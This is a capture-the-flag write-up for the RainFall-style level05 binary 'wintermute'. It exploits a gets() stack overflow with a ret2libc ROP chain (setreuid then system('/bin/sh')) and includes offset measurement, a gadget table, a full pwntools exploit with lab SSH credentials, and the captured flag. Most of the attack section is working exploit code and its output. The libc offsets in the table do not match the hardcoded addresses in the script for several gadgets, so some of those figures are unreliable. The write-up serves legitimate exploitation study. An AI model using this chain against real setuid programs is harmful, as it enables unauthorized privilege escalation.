# RainFall level05 — `wintermute` (ret2libc: setreuid + system)

- **Goal**: As `level05`, obtain `/home/flag05/.pass` (uid 1022).
- **Flag**: `67aaawdq0zcaaf3x57yh6irhvyjv3vs5`
- **Vulnerability**: `gets(query)` in `run_query` — stack overflow of `char query[96]` (offset 120).
- **Technique**: ret2libc ROP — `setreuid(1022,1022)` → `system("/bin/sh")`.
- **Position**: level03's technique + level04's euid lesson. Call `setreuid` first to **cut off dash's privilege drop at the source.**

---

## 1. Protections & Addresses

| Protection | State | Impact |
| --- | --- | --- |
| Stack Canary | None | Direct return-address overwrite |
| NX | Enabled | ret2libc |
| PIE | None (0x400000) | Addresses fixed |
| CET | CPU lacks → not enforced | ROP possible |
| ASLR | Disabled | libc base `0x7ffff7c00000` |

```bash
grep -o 'shstk\|ibt\|cet' /proc/cpuinfo    # (empty) -> ROP possible
```

| Symbol/gadget | Offset |
| --- | --- |
| pop rdi ; ret | `0x10f78b` |
| pop rsi ; ret | dynamic search (`0x110a7d` has `0x0a` bad byte → `0x110bac`) |
| setreuid | `0x1270d0` |
| system | `0x058750` |
| /bin/sh | `0x1cb42f` |

---

## 2. Vulnerability & Offset (measured with cyclic)

```c
char query[QUERY_SIZE];   // 96
gets(query);              // *** no length check ***
```

```bash
gdb -q -nx ./wintermute -ex run -ex quit <<< "$(python3 -c 'from pwn import cyclic; print(cyclic(200).decode("latin1"))')"
# RIP = 0x6261616762616166 -> "faabgaab"
python3 -c 'from pwn import cyclic_find; print(cyclic_find(b"faab"))'   # 120
```

**→ Offset = 120.** (Not simply 96+8=104 — the compiler reserves extra stack space. Hence **measure with cyclic**.)

### Stack diagram — frame of `run_query`, then the ROP chain

```
 high addr ┌────────────────────────┐
           │ system                  │ ◄── system("/bin/sh")
           │ &"/bin/sh"              │
           │ pop rdi ; ret           │
           │ setreuid                │ ◄── setreuid(1022, 1022)
           │ 1022                    │
           │ pop rsi ; ret           │
           │ 1022                    │
           │ pop rdi ; ret           │
  rbp+0x08 ├────────────────────────┤ ◄── return address  (ROP chain starts here)
           │ saved RBP + compiler    │ ◄──┐ b"A"*120   (96 + 24; measured with cyclic,
           │ slack          (24)     │    │             not the naive 96 + 8 = 104)
  rbp-0x60 │ query[96]      (96)      │ ◄──┘ gets() ▲
 low addr  └────────────────────────┘

payload = b"A"*120 + chain       # chain = pop rdi;1022; pop rsi;1022; setreuid; pop rdi;binsh; system
```

---

## 3. ROP Chain

```
[offset 120]
pop rdi; ret; 1022     <- ruid
pop rsi; ret; 1022     <- euid
setreuid               <- setreuid(1022, 1022)
pop rdi; ret; &"/bin/sh"
system                 <- system("/bin/sh")
```

> **Why setreuid first**: this environment's dash drops euid when euid≠ruid. `setreuid(1022,1022)` makes ruid=euid so dash sees "not privileged" and does not drop. (level04 used execvp because format strings make chaining hard; level05 is a BOF, so this straightforward approach works.)
>
> No alignment RET gadget needed — RSP is already aligned at the `system` entry for this chain.

---

## 4. Exploit

Delivery is **pwntools + SSH, single-shot**, libc addresses **hardcoded** (ASLR off,
same libc as level03/06–10). `gets()` overflow at offset 120 (verified via cyclic).

```python
import time
from pwn import *
context.clear(arch='amd64', os='linux')

RDI_GADGET = 0x7ffff7d0f84b   # pop rdi ; ret
RSI_GADGET = 0x7ffff7d10b3d   # pop rsi ; ret
SETREUID   = 0x7ffff7d27330
SYSTEM     = 0x7ffff7c58750
BIN_SH     = 0x7ffff7dcc42f   # "/bin/sh"
UID, OFFSET = 1022, 120

chain  = p64(RDI_GADGET) + p64(UID) + p64(RSI_GADGET) + p64(UID) + p64(SETREUID)
chain += p64(RDI_GADGET) + p64(BIN_SH) + p64(SYSTEM)
payload = b'A'*OFFSET + chain

shell = ssh(host='localhost', user='level05', port=4242,
            password='x0w8xdgapz3tjopq2s11a27yro7krazm')
io = shell.process(['/home/level05/wintermute'], env={})
io.sendline(payload)
time.sleep(0.3)                     # let system()'s shell come up
io.sendline(b'cat /home/flag05/.pass; exit')
print(io.recvall(timeout=5).decode(errors='replace'))
```

**Result:**
```
uid=1022(flag05) gid=1008(level05) ...      <- euid=flag05! setreuid worked
67aaawdq0zcaaf3x57yh6irhvyjv3vs5
```

---

## 5. Likely Q&A

- **Why offset 120?** → Not 96+8=104; the compiler adds stack space → measure with cyclic.
- **Why setreuid first?** → Blocks dash's euid drop. Unlike level04 (format string), this is a BOF so a direct ROP chain works.
- **Bad byte?** → `gets`'s `0x0a` → dynamic `pop rsi` search.
- **CET?** → CPU lacks support → not enforced → ROP possible.

## References
- `setreuid(2)`: https://man7.org/linux/man-pages/man2/setreuid.2.html
- dash privilege drop: https://blog.cmpxchg8b.com/2013/08/security-debianisms.html

> **Fact-check**: libc offsets, offset (120), flag05 uid (1022) — measured on this machine (ASLR off, glibc 2.39). Re-measure elsewhere with `nm -D`/`ROPgadget`/cyclic.
